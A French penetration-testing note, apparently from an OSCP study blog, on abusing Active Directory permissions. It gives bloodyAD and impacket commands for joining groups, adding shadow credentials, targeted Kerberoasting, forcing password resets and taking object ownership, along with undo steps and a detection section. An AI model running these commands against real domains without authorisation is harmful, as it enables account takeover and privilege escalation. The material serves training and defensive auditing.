---
lang: fr
title: "Abuser des permissions Active Directory"
permalink: /posts/abusing-active-directory-permissions/
date: 2026-12-27 11:00:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, acl, bloodhound]
description: "Lire une arête BloodHound dans le bon sens, associer chaque droit à une action, et annuler chaque modification."
---

## Quand l'utiliser

Avec un compte de domaine, quand aucune vulnérabilité évidente n'apparaît. Ces droits ont été donnés par un administrateur : les correctifs n'y changent rien, et c'est pourquoi ces chemins durent des années.

## Commandes rapides

Collectez les données pour BloodHound, puis demandez à l'annuaire ce que votre compte peut modifier :

```bash
bloodhound-ce-python -d corp.local -u user -p 'password' -ns 10.10.10.10 -c All --zip
bloodyAD -d corp.local --host dc01.corp.local -u user -p 'password' get writable
```

Pour raccourcir les commandes suivantes :

```bash
alias bad="bloodyAD -d corp.local --host dc01.corp.local -u user -p password"
```

## Comment ça marche

Une flèche de A vers B signifie que **A a un droit sur B**. La question est toujours la même : depuis les comptes que je tiens, quelle flèche sort ?

| Droit | Sur un utilisateur | Sur un groupe | Sur un ordinateur |
|---|---|---|---|
| `GenericAll` | tout ce qui suit | ajouter un membre | délégation (RBCD), clé |
| `GenericWrite` | SPN, clé | ajouter un membre | délégation (RBCD), clé |
| `ForceChangePassword` | nouveau mot de passe | | |
| `AddSelf` | | s'ajouter soi-même seulement | |
| `WriteDacl` | s'accorder le reste | idem | idem |
| `WriteOwner` | devenir propriétaire, puis `WriteDacl` | idem | idem |

### Rejoindre un groupe

```bash
bad add groupMember "IT Support" user
bad remove groupMember "IT Support" user
```

La nouvelle appartenance n'apparaît que dans un **nouveau** ticket ou une nouvelle session. Reconnectez-vous avant de conclure à un échec.

### Prendre un utilisateur, du plus discret au plus visible

**1. Ajouter une clé** (*shadow credentials*). Le mot de passe ne change pas. Le domaine doit accepter l'authentification par certificat :

```bash
bad add shadowCredentials target
bad remove shadowCredentials target --key <KEY_ID>
```

**2. Ajouter un SPN**, puis faire un [Kerberoasting](/posts/kerberoasting-and-as-rep-roasting/) sur ce compte. Cela ne marche que si le mot de passe est faible. La dernière ligne retire le SPN :

```bash
bad set object target servicePrincipalName -v "http/roast"
impacket-GetUserSPNs corp.local/user:'password' -dc-ip 10.10.10.10 -request-user target
bad set object target servicePrincipalName
```

**3. Changer le mot de passe.** Cela marche toujours, mais l'utilisateur est bloqué et vous ne pouvez pas remettre l'ancien. En mission, demandez d'abord l'accord :

```bash
bad set password target "Temp-Passw0rd-2026"
```

### De WriteOwner au contrôle total

```bash
bad set owner target user
bad add genericAll target user
bad remove genericAll target user
```

`set owner` affiche l'ancien propriétaire : notez-le, pour le remettre.

## Erreurs fréquentes

- **Lire la flèche à l'envers.** Vérifiez le sens avant de taper une commande.
- **Des données anciennes.** BloodHound montre l'état au moment de la collecte. Confirmez avec `get writable`.
- **`GenericWrite` sur un utilisateur n'est pas une réinitialisation de mot de passe.** Ce droit est distinct.
- **Un droit qui disparaît.** Les membres des groupes d'administration sont protégés : `SDProp` remet leurs permissions toutes les 60 minutes.
- **Oublier les groupes imbriqués.** Votre droit vient peut-être d'un groupe dans un groupe.
- **Retirer les clés sans `--key`.** bloodyAD supprime alors toutes les clés du compte, y compris une vraie clé Windows Hello. Notez celle que vous avez ajoutée.
- **Écraser un SPN existant.** `set object` remplace la valeur. Lisez-la d'abord avec `get object`.

## Détection et atténuation

- Lancer BloodHound sur son propre domaine, en partant des groupes les plus communs (`Domain Users`, `Authenticated Users`), et retirer les droits que personne ne peut justifier.
- Déléguer sur des unités d'organisation dédiées, jamais à la racine du domaine.
- Séparer les comptes d'administration par niveau, pour qu'un compte de support n'ait aucun droit sur un compte de serveur.
- Auditer les événements 5136 (objet modifié), 4724 (mot de passe réinitialisé), 4728, 4732 et 4756 (membre ajouté), avec des alertes sur les objets sensibles.

## Références

- [BloodHound : les arêtes](https://bloodhound.specterops.io/resources/edges/overview)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [MITRE ATT&CK T1098 : Account Manipulation](https://attack.mitre.org/techniques/T1098/)
